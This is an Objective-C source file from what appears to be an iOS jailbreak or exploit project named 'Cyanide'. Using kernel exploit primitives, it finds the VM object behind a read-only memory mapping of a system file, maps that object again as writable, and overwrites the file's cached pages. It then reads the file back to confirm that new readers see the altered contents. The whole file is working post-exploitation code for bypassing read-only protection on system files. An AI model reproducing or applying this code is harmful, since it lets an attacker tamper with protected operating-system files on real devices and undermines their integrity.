//
//  system_file_cache.m
//  Cyanide
//
//  See system_file_cache.h. The write test (a byte flipped and restored on a
//  CoreAddition font) passed on A18: a page written through the second
//  mapping is what every new reader of the file gets.
//

#import "system_file_cache.h"
#import "../LogTextView.h"
#import "../TaskRop/VM.h"
#import "../kexploit/kutils.h"
#import <fcntl.h>
#import <sys/mman.h>
#import <sys/stat.h>
#import <unistd.h>

static uint64_t sfc_own_vm_map(void)
{
    uint64_t task = task_self();
    return task ? task_get_vm_map(task) : 0;
}

static bool sfc_entry_for(uint64_t map, uint64_t address, struct VMEntryInfo *out)
{
    __block bool found = false;
    vm_map_iterate_entries(map, ^(uint64_t start, uint64_t end, uint64_t entry, BOOL *stop) {
        if (address < start || address >= end) return;
        found = vm_map_entry_info(entry, out);
        *stop = YES;
    });
    return found;
}

// The file is mapped read-only (which also faults its pages in) and its VM
// object mapped a second time, writable, chunk by chunk.
SystemFileCacheResult system_file_cache_write(NSString *path, NSData *data, size_t *stoppedAt)
{
    *stoppedAt = 0;
    const char *cpath = path.fileSystemRepresentation;
    int fd = open(cpath, O_RDONLY | O_CLOEXEC);
    struct stat st;
    if (fd < 0 || fstat(fd, &st) != 0 || st.st_size < 1) {
        if (fd >= 0) close(fd);
        return SystemFileCacheUnreadable;
    }
    size_t size = (size_t)st.st_size;
    if (data.length > size) {
        close(fd);
        return SystemFileCacheTooLarge;
    }
    uint8_t *map = mmap(NULL, size, PROT_READ, MAP_SHARED, fd, 0);
    close(fd);
    if (map == MAP_FAILED) return SystemFileCacheNotMapped;
    size_t page = (size_t)getpagesize();
    volatile uint8_t sink = 0;
    for (size_t off = 0; off < size; off += page) sink ^= map[off];   // fault every page in
    (void)sink;

    uint64_t vmMap = sfc_own_vm_map();
    struct VMEntryInfo e;
    bool ok = vmMap && sfc_entry_for(vmMap, (uint64_t)(uintptr_t)map, &e) && e.object &&
              e.end - e.start >= ((size + page - 1) & ~(page - 1));
    if (!ok) {
        munmap(map, size);
        return SystemFileCacheNoObject;
    }
    printf("[SYSFILE] %s: %zu bytes, entry 0x%llx-0x%llx object=0x%llx offset=0x%llx\n",
                cpath, size, e.start, e.end, e.object, e.offset);
    const uint8_t *src = data.bytes;
    const size_t chunk = 1u << 20;
    for (size_t off = 0; ok && off < size; off += chunk) {
        size_t len = MIN(chunk, ((size - off) + page - 1) & ~(page - 1));
        uint64_t addr = (uint64_t)(uintptr_t)(map + off);
        size_t valid = MIN(len, size - off);                       // bytes of the file in this chunk
        size_t fromData = off < data.length ? MIN(valid, data.length - off) : 0;
        struct VMShmem w = vm_map_file_object_range(e.object, e.offset + (addr - e.start), len);
        if (w.used) {
            uint8_t *dst = (uint8_t *)(uintptr_t)w.localAddress;
            if (fromData) memcpy(dst, src + off, fromData);
            if (valid > fromData) memset(dst + fromData, 0, valid - fromData);
            vm_shmem_release(&w, len);
            continue;
        }
        // A whole chunk wouldn't map (the object can report a smaller size
        // than the file): page by page, as the write test did.
        printf("[SYSFILE] chunk at 0x%zx (0x%zx bytes) didn't map; page by page\n", off, len);
        for (size_t p = 0; p < valid; p += page) {
            struct VMShmem pw = vm_map_file_object_range(e.object, e.offset + (addr - e.start) + p, page);
            if (!pw.used) {
                printf("[SYSFILE] page at 0x%zx didn't map either\n", off + p);
                *stoppedAt = off + p;
                ok = false;
                break;
            }
            uint8_t *dst = (uint8_t *)(uintptr_t)pw.localAddress;
            size_t n = MIN(page, valid - p);
            size_t fromHere = p < fromData ? MIN(n, fromData - p) : 0;
            if (fromHere) memcpy(dst, src + off + p, fromHere);
            if (n > fromHere) memset(dst + fromHere, 0, n - fromHere);
            vm_shmem_release(&pw, page);
        }
    }
    munmap(map, size);
    if (!ok) return SystemFileCachePageNotWritable;

    // What a new reader of the file gets now: the data, then zeros.
    fd = open(cpath, O_RDONLY | O_CLOEXEC);
    uint8_t *back = malloc(chunk);
    size_t same = 0;
    while (fd >= 0 && back && same < size) {
        size_t n = MIN(chunk, size - same);
        if (pread(fd, back, n, (off_t)same) != (ssize_t)n) break;
        size_t given = same < data.length ? MIN(n, data.length - same) : 0, i = 0;
        while (i < n && back[i] == (i < given ? src[same + i] : 0)) i++;
        same += i;
        if (i < n) break;
    }
    free(back);
    if (fd >= 0) close(fd);
    printf("[SYSFILE] %s: wrote %zu of %zu bytes, read back %zu correct\n", cpath, data.length, size, same);
    return same == size ? SystemFileCacheOK : SystemFileCacheNotSeen;
}
